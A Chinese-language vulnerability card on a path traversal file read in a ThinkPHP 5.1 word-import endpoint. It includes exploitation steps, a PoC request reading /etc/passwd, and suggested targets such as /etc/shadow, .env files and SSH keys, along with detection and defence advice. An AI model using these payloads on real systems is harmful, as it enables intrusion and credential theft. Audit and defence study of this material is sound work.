---
id: web-php-thinkphp51-words-import-file-get-contents-traversal-read
title: ThinkPHP 5.1 词库导入 file_get_contents(ROOT_PATH.words) 路径穿越任意文件读取：内容入库后经词库列表回显
type: scenario
domain: web
path: web/php
technique: thinkphp51-words-import-file-get-contents-traversal-read
aliases:
- words import 任意文件读取
- ThinkPHP 词库导入路径穿越
- file_get_contents ROOT_PATH 拼接
- 导入功能读取 /etc/passwd
- 文件读取入库回显
tags:
- php
- thinkphp
- file-read
- path-traversal
- code-audit
- file-get-contents
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T05:09:34+08:00'
  notes: 已对照原文与12张图核对：words.php import() 中 file_get_contents(env('ROOT_PATH').$param['words']) 无过滤、POST words 路径穿越，响应 成功导入9条，词库列表回显 /etc/passwd 行，均与图10-12一致。修正 PoC/正文穿越深度：原文截图请求为 words=../../../etc/passwd（三级），卡内原写 ../../（两级），已同步改为三级。dedup 复核：编辑器 file_get_contents 直接回显卡入口与数据流不同（本卡两段式入库外带），force 新增成立；dup-scan 无涉及本卡 pair。SQLi 与 UEditor/反序列化等未成立项未建卡，合理。未验证点：PoC 未在本机执行；原文无受影响版本区间，未设 affected_versions。
---

## 一句话结论

基于 ThinkPHP 5.1 的应用在词库导入接口 `/seller/Words/import` 中把 POST 参数 `words` 直接拼到 `env('ROOT_PATH')` 之后交给 `file_get_contents()`，没有做路径规范化或白名单；提交 `words=../../../etc/passwd` 即可用 `../` 穿越读取服务器任意可读文件，文件内容再经 `batchAddWord()` 按行写入词库表，最后从词库列表页或数据库查询中读回，形成「文件读取 → 数据库回显」的完整外带链。

## 原理

- **Source**：`$param = input('post.')` 取整个 POST 数组，`words` 参数完全由攻击者控制；只做了 `empty($param['words'])` 非空检查，没有任何路径过滤。
- **Sink**：`file_get_contents(env('ROOT_PATH') . $param['words'])`。`env('ROOT_PATH')` 是项目根目录的绝对路径（如 `/var/www/`），拼接后交给 PHP 文件函数；`file_get_contents` 不解析 URL 白名单、不拒绝 `../`，由操作系统在打开文件时做路径归一化，因此 `ROOT_PATH/../../../etc/passwd` 会落到目标路径。
- **为什么能回显**：接口返回的 JSON 里没有文件内容，代码把读到的字符串交给 `$wordModel->batchAddWord($param['cate_id'], $words)`，按换行拆分成词条写入 word 表；攻击者随后访问词库/分组管理页面即可看到这些「词条」，或者用同文章中的聊天日志 SQL 注入直接 `SELECT` word 表读出内容。即使目标只开放后台页面，也形成可回读的闭环。
- **穿越深度**：`env('ROOT_PATH')` 的层级决定 `../` 数量；示例环境用 `../../../etc/passwd` 成功（项目根距 `/` 三级），实际部署可按目录结构、报错泄露的路径或常见 web 根（`/var/www/html`、`/www/wwwroot/xxx`）逐步增加 `../`。
- **限制**：若 PHP 配置了 `open_basedir`，`file_get_contents` 只能读取允许目录内的文件，需要结合 open_basedir 绕过；按行入库意味着二进制文件或多行配置可逐行保存，但超长单行可能被字段长度截断。

## 触发条件

- 基于 ThinkPHP 5.1 的应用存在 `/seller/Words/import` 这类导入功能，且接口可访问（seller 登录态，或应用未做鉴权）。
- `words` 参数非空；`ROOT_PATH` 可预测或能从报错/静态资源路径推断；`../` 深度足够回到根目录。
- PHP 未设置 `open_basedir`，或目标文件位于允许目录内；运行用户对目标文件有读权限。
- word 表可写入，并且存在词库列表页面或 SQL 注入等回读通道。

## 利用步骤

1. 访问 `/seller/Words/import` 确认存在导入表单与 POST 接口（源码中 `request()->isPost()` 分支）。
2. 提交 `words=../../../etc/passwd&cate_id=1`，观察响应是否为 `成功导入 N 条`；N 即文件行数。
3. 打开词库/分组管理列表查看新增词条；若页面不可见，用同应用 SQL 注入查询 word 表（`WHERE cate_id=1`）取回内容。
4. 按 `成功导入` 的条数判断读取是否成功，再调整 `../` 深度读取 `/etc/shadow`、应用 `.env`、数据库配置、SSH 私钥等敏感文件。
5. 对多行文件逐行拼接；如需完整二进制文件，可多次读取或寻找其它整段回显接口。

## PoC

```http
POST /seller/Words/import HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<seller session>

words=../../../etc/passwd&cate_id=1
```

响应：

```json
{"code":0,"data":[],"msg":"成功导入 9 条"}
```

漏洞代码要点（`/seller/controller/words.php`）：

```php
public function import()
{
    if (request()->isPost()) {
        $param = input('post.');
        if (empty($param['words'])) {
            return json(['code' => -1, 'data' => '', 'msg' => '请上传文件']);
        }
        $words = file_get_contents(env('ROOT_PATH') . $param['words']);
        $wordModel = new Word();
        $res = $wordModel->batchAddWord($param['cate_id'], $words);
        return json($res);
    }
    // ...
}
```

词库列表中可见 `ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin` 等 `/etc/passwd` 行，证明文件内容已入库并可回读。

## 变体与关联

- 变体：`words` 换成绝对路径式穿越（`../../../../etc/passwd`、`../.././etc/passwd`），按部署深度调整；Windows 下可用 `..\..\windows\win.ini`。
- 变体：目标配置 `open_basedir` 时，先确认允许目录，再读取应用目录内配置、缓存与日志；必要时结合 open_basedir 绕过手法。
- 变体：若 `batchAddWord` 对内容做了长度截断，优先读取凭证类短文件（`.env`、`config/database.php`、`/etc/shadow` 的单行哈希）。
- 关联：[[web-php-taocms-file-manager-arbitrary-read-write-delete]]（后台文件管理参数路径可控的任意读）、[[web-php-file-inclusion-h3c-mds-syscorefile-filename-traversal-read]]（文件名参数穿越读文件）、[[web-php-open-basedir-bypass-classic-methods]]（`open_basedir` 受限时的读取绕过）。
- 注意：原文未给出完整源码上下文与 `batchAddWord` 实现，导入条数与拆分规则按响应与数据库列表推断。

## 检测与防御

- 检测：审计 `file_get_contents(`、`fopen(`、`readfile(` 参数中直接拼接 `input(`/`$_GET`/`$_POST` 的代码；重点看「导入/上传/读取本地文件」功能。
- 检测：请求参数中出现 `../`、`..\\`、`/etc/passwd`、`.env` 等路径特征，且响应出现「成功导入 N 条」等异常成功提示；监控 word 表短时间内大量新增词条。
- 防御：文件路径使用固定白名单映射，或 `basename()` 后再拼接固定目录；用 `realpath()` 校验最终路径仍位于允许根目录内；配置 `open_basedir` 限制读取范围；导入功能改为上传文件后由服务端在临时目录处理，禁止传入服务器路径。
- 响应：删除异常导入的词条，轮换被读文件中的凭据；检查同一接口是否被用于读取 `.env`/私钥等更敏感文件。
